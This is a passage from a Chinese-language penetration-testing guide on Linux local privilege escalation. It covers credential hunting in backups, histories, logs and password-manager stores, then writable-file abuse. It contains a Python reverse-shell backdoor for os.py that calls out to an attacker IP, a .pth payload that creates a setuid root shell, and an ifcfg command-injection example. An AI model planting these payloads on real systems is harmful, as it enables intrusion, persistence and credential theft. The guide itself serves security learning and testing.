以下目录可能包含备份或有用信息：**/tmp**、**/var/tmp**、**/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root**（你可能无法读取最后一个目录，但还是试试）

```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### <span class="translation-source-anchor" id="weird-locationowned-files"></span>可疑位置/归属文件

```bash
#root owned files in /home folders
find /home -user root 2>/dev/null
#Files owned by other users in folders owned by me
for d in `find /var /etc /home /root /tmp /usr /opt /boot /sys -type d -user $(whoami) 2>/dev/null`; do find $d ! -user `whoami` -exec ls -l {} \; 2>/dev/null; done
#Files owned by root, readable by me but not world readable
find / -type f -user root ! -perm -o=r 2>/dev/null
#Files owned by me or world writable
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
#Writable files by each group I belong to
for g in `groups`;
      do printf "  Group $g:\n";
      find / '(' -type f -or -type d ')' -group $g -perm -g=w ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
      done
done
```

### <span class="translation-source-anchor" id="modified-files-in-last-mins"></span>最近几分钟内修改的文件

```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" ! -path "/var/lib/*" 2>/dev/null
```

### <span class="translation-source-anchor" id="sqlite-db-files"></span>SQLite 数据库文件

```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

对于可读的应用程序数据库，检查表名和列名，寻找用户名和密码哈希。找到哈希、还原其密码，以及证明该密码被本地账户复用，是彼此独立的步骤；仅凭一个通用的 32 位十六进制字符串，无法推断它是 MD5，也无法证明能够访问账户。

### <span class="translation-source-anchor" id="_history-sudo_as_admin_successful-profile-bashrc-httpdconf-plan-htpasswd-git-credentials-rhosts-hostsequiv-dockerfile-docker-composeyml-files"></span>\*\_history、.sudo_as_admin_successful、profile、bashrc、httpd.conf、.plan、.htpasswd、.git-credentials、.rhosts、hosts.equiv、Dockerfile、docker-compose.yml 文件

```bash
find / -type f \( -name "*_history" -o -name ".sudo_as_admin_successful" -o -name ".profile" -o -name "*bashrc" -o -name "httpd.conf" -o -name "*.plan" -o -name ".htpasswd" -o -name ".git-credentials" -o -name "*.rhosts" -o -name "hosts.equiv" -o -name "Dockerfile" -o -name "docker-compose.yml" \) 2>/dev/null
```

如果可读的 shell 历史记录中有一条 `sudo` 命令，后面紧跟着一行简短且看起来像密码的内容，请手动检查其前后几行。输入到常规 `sudo` 提示符中的密码不会保存到 shell 历史记录中；后续一行内容只能说明可能是意外输入到 shell 中，并不能证明它是有效密码。`.sudo_as_admin_successful` 标记记录的是曾经使用过 sudo，而不是当前仍获授权。

### <span class="translation-source-anchor" id="hidden-files"></span>隐藏文件

```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="scriptbinaries-in-path"></span>**PATH 中的脚本/二进制文件**

```bash
for d in `echo $PATH | tr ":" "\n"`; do find $d -name "*.sh" 2>/dev/null; done
for d in `echo $PATH | tr ":" "\n"`; do find $d -type f -executable 2>/dev/null; done
```

### <span class="translation-source-anchor" id="web-files"></span>**Web 文件**

```bash
ls -alhR /var/www/ 2>/dev/null
ls -alhR /srv/www/htdocs/ 2>/dev/null
ls -alhR /usr/local/www/apache22/data/
ls -alhR /opt/lampp/htdocs/ 2>/dev/null
```

### <span class="translation-source-anchor" id="backups"></span>**备份**

除了检查备份目录中可读的文件，也要检查**名称**中包含 `backup` 的文件：即使归档文件名不透明或带有加密扩展名，其中仍可能包含旧的应用程序数据。加密归档文件只是潜在的泄露源。密码恢复、检查归档内容、还原应用程序哈希，以及确认该密码是否被 Unix 账户复用，是需要分别核实的步骤；归档中的哈希并不能证明可以登录本地账户。

可读的虚拟机备份也值得进行同样的检查。VirtualBox 的 `.vbox` 配置文件可以标识已附加的 `.vdi` 镜像，并包含加密磁盘密钥的元数据；[VirtualBox 文档说明，加密数据密钥存储在虚拟机配置中](https://docs.oracle.com/en/virtualization/virtualbox/7.0/user/AdvancedTopics.html)。只有在配置文件和镜像都可访问的情况下，才可能进行离线磁盘检查。客户机卷可能还有自己的 [LUKS 加密层](https://gitlab.com/cryptsetup/cryptsetup/-/blob/main/man/cryptsetup.8.adoc)，需要单独的密钥。即使在获得授权并解密后，旧脚本或配置中仍可能包含密码；在将其称为本地提权之前，必须确认该凭据目前对某个主机账户仍有效，并确认该账户实际生效的 `sudo` 策略允许执行特权命令。被动枚举期间，仅盘点路径和权限，不要复制、解密或挂载镜像。

检查可读归档文件时，先列出成员名称，再提取任何内容：即使实时文件受到保护，其中也可能包含隐藏的身份验证文件、恢复码材料或 SSH 密钥。文件名只能提供线索；应另行验证其中的材料以及是否存在账户复用。

优先检查备份目录中**由其他用户拥有且可读的归档文件**，尤其是由 root 拥有的归档文件，以及通过组成员权限可以访问的文件。即使实时文件副本受到保护，旧归档中仍可能包含配置或身份验证密钥。对于 [Backrest](https://garethgeorge.github.io/backrest/) 这类本地备份 UI，请检查服务实际使用的账户，以及权限较低的用户是否能够读取其配置或通过 UI 进行身份验证。其 [钩子](https://garethgeorge.github.io/backrest/docs/hooks)和 [restic 命令接口](https://github.com/garethgeorge/backrest/blob/main/proto/v1/service.proto)可以使用守护进程的文件和命令权限；仅凭监听地址是回环地址，无法判断其影响。Backrest 的 `passwordBcrypt` 是其[身份验证代码](https://github.com/garethgeorge/backrest/blob/main/internal/auth/auth.go)中的 base64 编码 bcrypt 哈希值，而非明文密码。在将暴露的存档或 UI 视为权限边界之前，请确认服务身份、凭据是否可用，以及是否有权访问相关计划或存储库。

```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### <span class="translation-source-anchor" id="known-files-containing-passwords"></span>包含密码的已知文件

阅读 [**linPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS) 的代码，它会搜索**多个可能包含密码的文件**。\
你也可以使用**另一个有用的工具**来完成这项工作：[**LaZagne**](https://github.com/AlessandroZ/LaZagne)。它是一个开源应用程序，可用于检索存储在 Windows、Linux 和 Mac 本地计算机上的大量密码。

如果可以读取 `/etc/guacamole/guacamole.properties`，请检查其中的 `mysql-*`、`postgresql-*` 或 `sqlserver-*` 数据库连接设置。如果账户获准读取 Guacamole JDBC 表，`guacamole_connection_parameter` 中可能包含已保存的 SSH `username`、`password`、`private-key` 或 `passphrase` 值。先查看连接 ID 和参数名称，然后仅检查相关行；已保存的值可能是动态令牌或保管库引用，而非可重复使用的机密信息。参见 [Guacamole JDBC 架构](https://guacamole.apache.org/doc/gug/jdbc-auth-schema.html)和 [SSH 连接参数](https://guacamole.apache.org/doc/gug/configuring-guacamole.html)。

[pswm 密码管理器](https://github.com/Julynx/pswm#usage)默认将加密保管库存储在 `~/.local/share/pswm/pswm`。如果能看到其他用户的保管库，请检查其所有权，以及你的账户是否确实能够读取它。仅凭保管库路径无法得知凭据；恢复其主密码、找到可重复使用的账户密码，以及确认该账户的权限，是彼此独立的步骤。

[Passpie 的默认数据库](https://passpie.readthedocs.io/en/latest/faq.html#what-is-a-passpie-database)位于 `~/.passpie/`，其中包含 `.keys` 密钥环，以及各组目录下加密的 `.pass` 凭据文件。看到数据库目录只能提供一个路径线索：请确认你能访问密钥和相关加密条目、是否需要主密码短语，以及恢复出的凭据是否属于权限更高的账户。Passpie 也支持[自定义数据库路径](https://passpie.readthedocs.io/en/latest/getting_started.html#multiple-databases)，因此默认路径并不能涵盖所有情况。自动化枚举应仅列出元数据，不应导出凭据或打印密钥材料。

### <span class="translation-source-anchor" id="logs"></span>日志

如果你可以读取日志，或许能在其中找到**有用/机密信息**。日志越奇怪，可能就越有意思。\
此外，某些配置“**糟糕**”（可能被植入后门？）的**审计日志**可能会让你在审计日志中**记录密码**，具体说明见这篇文章： [https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/).<sup>[[36]](#references)</sup>

```bash
aureport --tty | grep -E "su |sudo " | sed -E "s,su|sudo,${C}[1;31m&${C}[0m,g"
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

要**读取日志，** [**adm**](../../user-information/interesting-groups-linux-pe/index.html#adm-group) 组会很有帮助。

### <span class="translation-source-anchor" id="shell-files"></span>Shell 文件

```bash
~/.bash_profile # if it exists, read it once when you log in to the shell
~/.bash_login # if it exists, read it once if .bash_profile doesn't exist
~/.profile # if it exists, read once if the two above don't exist
/etc/profile # only read if none of the above exists
~/.bashrc # if it exists, read it every time you start a new shell
~/.bash_logout # if it exists, read when the login shell exits
~/.zlogin #zsh shell
~/.zshrc #zsh shell
```

### <span class="translation-source-anchor" id="generic-creds-searchregex"></span>通用凭据搜索/正则表达式

还应检查文件**名称**或**内容**中是否包含“**password**”一词，并检查日志中的 IP 地址和电子邮件地址，以及哈希值正则表达式。\
我不会在这里列出如何完成所有这些操作，但如果你感兴趣，可以查看 [**linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/blob/master/linPEAS/linpeas.sh) 执行的最后几项检查。

## <span class="translation-source-anchor" id="writable-files"></span>可写文件

### <span class="translation-source-anchor" id="python-library-hijacking"></span>Python 库劫持

如果你知道 Python 脚本将从**哪里**执行，并且你**可以写入**该文件夹，或者可以**修改 Python 库**，那么你就可以修改操作系统库并植入后门（如果你能写入 Python 脚本的执行目录，就复制并粘贴 os.py 库）。

要**给库植入后门**，只需在 os.py 库末尾添加以下一行（更改 IP 和 PORT）：

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.14",5678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

#### <span class="translation-source-anchor" id="writable-pth-processed-by-siteaddsitedir"></span>由 `site.addsitedir()` 处理的可写 `.pth` 文件

不要将 `site.addsitedir(DIR)` 视为等同于 `sys.path.append(DIR)`。它还会处理 `DIR` 中的每个 `*.pth` 文件。以 `import` 开头、后接空格或制表符的行会作为 Python 代码执行。路径行则会相对于 site 目录解析，并且仅在路径存在时才会添加。<sup>[[38]](#references)</sup>

如果一个允许通过 sudo 执行或以其他方式拥有特权的 Python 程序，对当前用户或其所属组可写的目录调用 `site.addsitedir()`，就会造成权限提升。特权程序设置导入路径时、分派其正常操作之前，就会运行 `.pth` 中的代码。<sup>[[38]](#references)[[39]](#references)</sup>

```bash
# Find explicit consumers and inspect every selected directory's ownership
grep -R "site\.addsitedir" /opt /usr/local 2>/dev/null
namei -l /opt/app/plugins/dev
find /opt/app/plugins/dev -maxdepth 1 -type f -name '*.pth' -ls

# Verify execution through a one-line path configuration file
printf '%s\n' "import os; os.system('id')" > /opt/app/plugins/dev/probe.pth
sudo /usr/bin/python3 /opt/app/controller.py status
```

可执行的 `.pth` 内容必须位于同一行，但可以用分号分隔多条语句。例如，root 权限下的执行路径可以创建一个 setuid 的 Bash 副本；使用 `-p` 调用 Bash，以保留其有效 ID。<sup>[[39]](#references)</sup>

```bash
printf '%s\n' "import os; os.system('cp /bin/bash /tmp/rootshell; chmod 4755 /tmp/rootshell')" \
  > /opt/app/plugins/dev/pwn.pth
sudo /usr/bin/python3 /opt/app/controller.py status
/tmp/rootshell -p
```

`-S` 选项只会禁用 Python 自动进行的 `site` 初始化。它无法保护显式导入 `site` 并调用 `site.addsitedir()` 的程序。从特权导入路径中移除攻击者可写的目录，并确保目录及其 `.pth` 文件归特权管理员所有，且只有该管理员可以写入。<sup>[[38]](#references)[[39]](#references)</sup>

### <span class="translation-source-anchor" id="logrotate-exploitation"></span>利用 logrotate

当特权 `logrotate` 任务实际轮转某个日志时，如果低权限用户能够在轮转期间替换或重定向该日志所在目录，就可能形成跨用户文件写入路径。仅凭日志可写只能作为线索。请确认当前生效的具体规则及其 `create`、`olddir` 和 `su` 指令，调度程序的有效身份，日志父目录的写入和搜索权限，以及已安装的构建版本和策略是否允许更改目标路径。此外，之后还必须由特权 shell 加载生成的文件，写入启动文件才会转化为命令执行。检查调度安排、规则、版本/打包信息和路径元数据，不要触发日志轮转或尝试竞态攻击。

> [!TIP]
> 不要仅凭 `3.18.0` 或任何版本字符串来判断是否可利用。[上游变更日志](https://github.com/logrotate/logrotate/blob/main/ChangeLog.md)记录了多个版本中针对目录和符号链接的加固措施，各发行版也可能回移植修复。[上游手册](https://github.com/logrotate/logrotate/blob/main/logrotate.8.in)建议：当 root 轮转由非特权用户控制目录中的日志时，应使用 `su`；请核实实际生效的规则和行为。

有关该漏洞的更多详细信息，请参阅此页面：[https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition)。<sup>[[37]](#references)</sup>

你可以使用 [**logrotten**](https://github.com/whotwagner/logrotten) 利用此漏洞。

此漏洞与 [**CVE-2016-1247**](https://www.cvedetails.com/cve/CVE-2016-1247/) **（nginx 日志）** 非常相似，因此每当发现可以篡改日志时，都要检查由谁管理这些日志，并确认能否通过用符号链接替换日志来提升权限。

### <span class="translation-source-anchor" id="etcsysconfignetwork-scripts-centosredhat"></span>/etc/sysconfig/network-scripts/（CentOS/Red Hat）

**漏洞参考：** [**https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure\&qid=e026a0c5f83df4fd532442e1324ffa4f**](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f)。<sup>[[20]](#references)</sup>

当低权限用户能够创建或修改 `ifcfg-*` 文件，**并且**特权网络激活路径会读取该确切文件时，就值得将其列为审查线索。确认实际生效的文件和目录权限、所选接口、已安装的 `ifup`/`ifdown` 实现，以及是谁调用它。仅仅文件可写并不会导致代码执行。[Red Hat 的 RHEL 7 网络指南](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/networking_guide/sec-using_networkmanager_with_sysconfig_files)区分了传统网络脚本与 NetworkManager：后者本身不会触发前者。[RHEL 8 文档](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/configuring_and_managing_networking/assembly_legacy-network-scripts-support-in-rhel_configuring-and-managing-networking) 指出，其默认的 `ifup`/`ifdown` 使用 NetworkManager，而可选的传统软件包则提供 shell 脚本。

在实际使用特权传统脚本的系统上，未加引号且由 shell 加载的 `ifcfg-*` 赋值（例如 `NAME=`）可能越过代码执行边界。请验证具体的解析器、值和激活路径；不要仅凭文件名或系统中存在 NetworkManager 就推断会进行 shell 解析。一种单独的越界途径是：允许通过 sudo 运行的包装程序将调用者输入写入 `ifcfg-*` 文件，然后调用传统的 `ifup`；即使调用者无法直接编辑该文件，也可能触发此问题。

例如：_/etc/sysconfig/network-scripts/ifcfg-1337_

```bash
NAME=Network /bin/id
ONBOOT=yes
DEVICE=eth0
```

（_注意 Network 和 /bin/id 之间的空格_）

### <span class="translation-source-anchor" id="init-initd-systemd-and-rcd"></span>**init、init.d、systemd 和 rc.d**

`/etc/init.d` 目录存放的是 System V init（SysVinit）的**脚本**，这是**经典的 Linux 服务管理系统**。其中包含用于`start`、`stop`、`restart`以及有时用于`reload`服务的脚本。这些脚本可以直接执行，也可以通过 `/etc/rc?.d/` 中的符号链接执行。Red Hat 系统中的另一条路径是 `/etc/rc.d/init.d`。

另一方面，`/etc/init` 与 **Upstart** 相关；Upstart 是 Ubuntu 引入的较新**服务管理**系统，使用配置文件来执行服务管理任务。尽管已转向 Upstart，由于 Upstart 中的兼容层，SysVinit 脚本仍与 Upstart 配置一同使用。

**systemd** 是一种现代化的初始化和服务管理器，提供按需启动守护进程、管理自动挂载以及创建系统状态快照等高级功能。它将文件分别组织在发行版软件包使用的 `/usr/lib/systemd/` 和管理员修改使用的 `/etc/systemd/system/` 中，从而简化系统管理流程。<sup>[[21]](#references)</sup>

## <span class="translation-source-anchor" id="other-tricks"></span>其他技巧

### <span class="translation-source-anchor" id="nfs-privilege-escalation"></span>NFS 权限提升


{{#ref}}
../../interesting-files-permissions/nfs-no_root_squash-misconfiguration-pe.md
{{#endref}}

### <span class="translation-source-anchor" id="escaping-from-restricted-shells"></span>逃逸受限 Shell


{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

### Cisco - vManage


{{#ref}}
../../../network-services-pentesting/cisco-sd-wan-manager-local-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="android-rooting-frameworks-manager-channel-abuse"></span>Android root 框架：管理器通道滥用

Android root 框架通常会挂钩系统调用，以便向用户空间管理器开放内核特权功能。管理器身份验证薄弱（例如，基于文件描述符顺序的签名检查或不安全的密码方案）可能使本地应用冒充管理器，并在已获取 root 权限的设备上进一步提升至 root 权限。此处可了解更多信息和利用详情：


{{#ref}}
../../../mobile-pentesting/android-app-pentesting/android-rooting-frameworks-manager-auth-bypass-syscall-hook.md
{{#endref}}

## <span class="translation-source-anchor" id="vmware-tools-service-discovery-lpe-cwe-426-via-regex-based-exec-cve-2025-41244"></span>通过基于正则表达式的 exec 实现 VMware Tools 服务发现本地权限提升（CWE-426）（CVE-2025-41244）

VMware Tools/Aria Operations 中由正则表达式驱动的服务发现功能可从进程命令行中提取二进制文件路径，并在特权上下文中使用 -v 执行该文件。宽松的匹配模式（例如使用 \S）可能会匹配攻击者在可写位置预先放置的侦听程序（例如 /tmp/httpd），从而以 root 身份执行代码（CWE-426 不可信搜索路径）。<sup>[[27]](#references)</sup>

此处可了解更多信息，并查看适用于其他发现/监控技术栈的通用模式：

{{#ref}}
../../main-system-information/kernel-lpe-cves/vmware-tools-service-discovery-untrusted-search-path-cve-2025-41244.md
{{#endref}}

## <span class="translation-source-anchor" id="kernel-security-protections"></span>内核安全防护

- [https://github.com/a13xp0p0v/kconfig-hardened-check](https://github.com/a13xp0p0v/kconfig-hardened-check)
- [https://github.com/a13xp0p0v/linux-kernel-defence-map](https://github.com/a13xp0p0v/linux-kernel-defence-map)

## <span class="translation-source-anchor" id="more-help"></span>更多帮助

[静态 impacket 二进制文件](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="linuxunix-privesc-tools"></span>Linux/Unix 权限提升工具

### <span class="translation-source-anchor" id="best-tool-to-look-for-linux-local-privilege-escalation-vectors-linpeas"></span>**用于查找 Linux 本地权限提升途径的最佳工具：** [**LinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)

**LinEnum**：[https://github.com/rebootuser/LinEnum](https://github.com/rebootuser/LinEnum)（-t 选项）\
**Enumy**：[https://github.com/luke-goddard/enumy](https://github.com/luke-goddard/enumy)\
**Unix 权限提升检查工具：** [http://pentestmonkey.net/tools/audit/unix-privesc-check](http://pentestmonkey.net/tools/audit/unix-privesc-check)\
**Linux 权限检查器：** [www.securitysift.com/download/linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py)\
**BeeRoot：** [https://github.com/AlessandroZ/BeRoot/tree/master/Linux](https://github.com/AlessandroZ/BeRoot/tree/master/Linux)\
**Kernelpop：** 枚举 Linux 和 Mac 中的内核漏洞 [https://github.com/spencerdodd/kernelpop](https://github.com/spencerdodd/kernelpop)\
**Mestaploit：** _**multi/recon/local_exploit_suggester**_\
**Linux 漏洞利用建议工具：** [https://github.com/mzet-/linux-exploit-suggester](https://github.com/mzet-/linux-exploit-suggester)\
**EvilAbigail（需要物理访问）：** [https://github.com/GDSSecurity/EvilAbigail](https://github.com/GDSSecurity/EvilAbigail)\
**更多脚本汇编**：[https://github.com/1N3/PrivEsc](https://github.com/1N3/PrivEsc)



## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [0xdf – HTB Planning（Crontab UI 权限提升、复用 zip -P 凭据）](https://0xdf.gitlab.io/2025/09/13/htb-planning.html)
- [2] [0xdf – HTB Era：为 cron 执行的监控程序伪造 .text_sig 载荷](https://0xdf.gitlab.io/2025/11/29/htb-era.html)
- [3] [0xdf – Holiday Hack Challenge 2025：Neighborhood Watch 绕过（sudo env_keep PATH 劫持）](https://0xdf.gitlab.io/holidayhack2025/act1/neighborhood-watch)
- [4] [alseambusher/crontab-ui](https://github.com/alseambusher/crontab-ui)
- [5] [Linux 基础权限提升](https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/)
- [6] [Linux 权限提升指南](https://payatu.com/guide-linux-privilege-escalation/)
- [7] [攻击与防御：2016 年 Linux 权限提升技术](https://pen-testing.sans.org/resources/papers/gcih/attack-defend-linux-privilege-escalation-techniques-2016-152744)
- [8] [没人会想到命令执行!](http://0x90909090.blogspot.com/2015/07/no-one-expect-command-execution.html)
- [9] [Sudo（LD_PRELOAD）（Linux 权限提升）](https://touhidshaikh.com/blog/?p=827)
- [10] [lpeworkshop – 实验练习讲解 - Linux.pdf](https://github.com/sagishahar/lpeworkshop/blob/master/Lab%20Exercises%20Walkthrough%20-%20Linux.pdf)
- [11] [frizb/Linux-Privilege-Escalation：Linux 权限提升技巧与窍门](https://github.com/frizb/Linux-Privilege-Escalation)
- [12] [lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits)
- [13] [rtcrowley/linux-private-i：Linux 枚举与权限提升工具](https://github.com/rtcrowley/linux-private-i)
- [14] [什么是套接字？](https://www.linux.com/news/what-socket/)
- [15] [Peppo（Proving Grounds）解题报告](https://muzec0318.github.io/posts/PG/peppo.html)
- [16] [进入 D-BUS](https://www.linuxjournal.com/article/7744)
- [17] [SUID 可执行文件 Linux 权限提升](https://blog.certcube.com/suid-executables-linux-privilege-escalation/)
- [18] [Sudo 第二部分 – Linux 权限提升](https://juggernaut-sec.com/sudo-part-2-lpe)
- [19] [如何在 Linux 上管理 ACL](https://linuxconfig.org/how-to-manage-acls-on-linux)
- [20] [通过 network-scripts 获取 Redhat/CentOS root 权限](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f)
- [21] [什么是 systemd？](https://www.linode.com/docs/guides/what-is-systemd/)
- [22] [0xdf – HTB Eureka（通过日志进行 bash 算术注入，完整攻击链）](https://0xdf.gitlab.io/2025/08/30/htb-eureka.html)
- [23] [GNU Bash 手册 – BASH_ENV（非交互式启动文件）](https://www.gnu.org/software/bash/manual/bash.html#index-BASH_005fENV)
- [24] [0xdf – HTB Environment（sudo env_keep BASH_ENV → root）](https://0xdf.gitlab.io/2025/09/06/htb-environment.html)
- [25] [0xdf – HTB Previous（sudo terraform dev_overrides + TF_VAR 符号链接提权）](https://0xdf.gitlab.io/2026/01/10/htb-previous.html)
- [26] [0xdf – HTB Slonik（pg_basebackup 定时任务复制 → SUID bash）](https://0xdf.gitlab.io/2026/02/12/htb-slonik.html)
- [27] [NVISO – 你说出它的名字，VMware 就会将其提升（CVE-2025-41244）](https://blog.nviso.eu/2025/09/29/you-name-it-vmware-elevates-it-cve-2025-41244/)
- [28] [Stratascale – CVE-2025-32463：Sudo Chroot 权限提升](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/)
- [29] [Rich Mirch – CVE-2025-32462 和 CVE-2025-32463 Sudo 权限提升漏洞](https://blog.mirch.io/sudo-elevation-of-privilege-vulnerabilities/)
- [30] [0xdf – HTB：Browsed](https://0xdf.gitlab.io/2026/03/28/htb-browsed.html)
- [31] [PEP 3147 – PYC 仓库目录](https://peps.python.org/pep-3147/)
- [32] [Python importlib 文档](https://docs.python.org/3/library/importlib.html)
- [33] [polkit/polkit 问题 #74](https://gitlab.freedesktop.org/polkit/polkit/issues/74)
- [34] [mirchr/security-research](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh)
- [35] [@paragonsec 发布的推文](https://twitter.com/paragonsec/status/1071152249529884674)
- [36] [redsiege.com - Linux 上记录密码](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux)
- [37] [tech.feedyourhead.at - logrotate 竞争条件详解](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition)
- [38] [Python 3.10 文档 – `site` 和路径配置文件](https://docs.python.org/3.10/library/site.html)
- [39] [0xdf – HTB：SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
{{#include ../../../banners/hacktricks-training.md}}
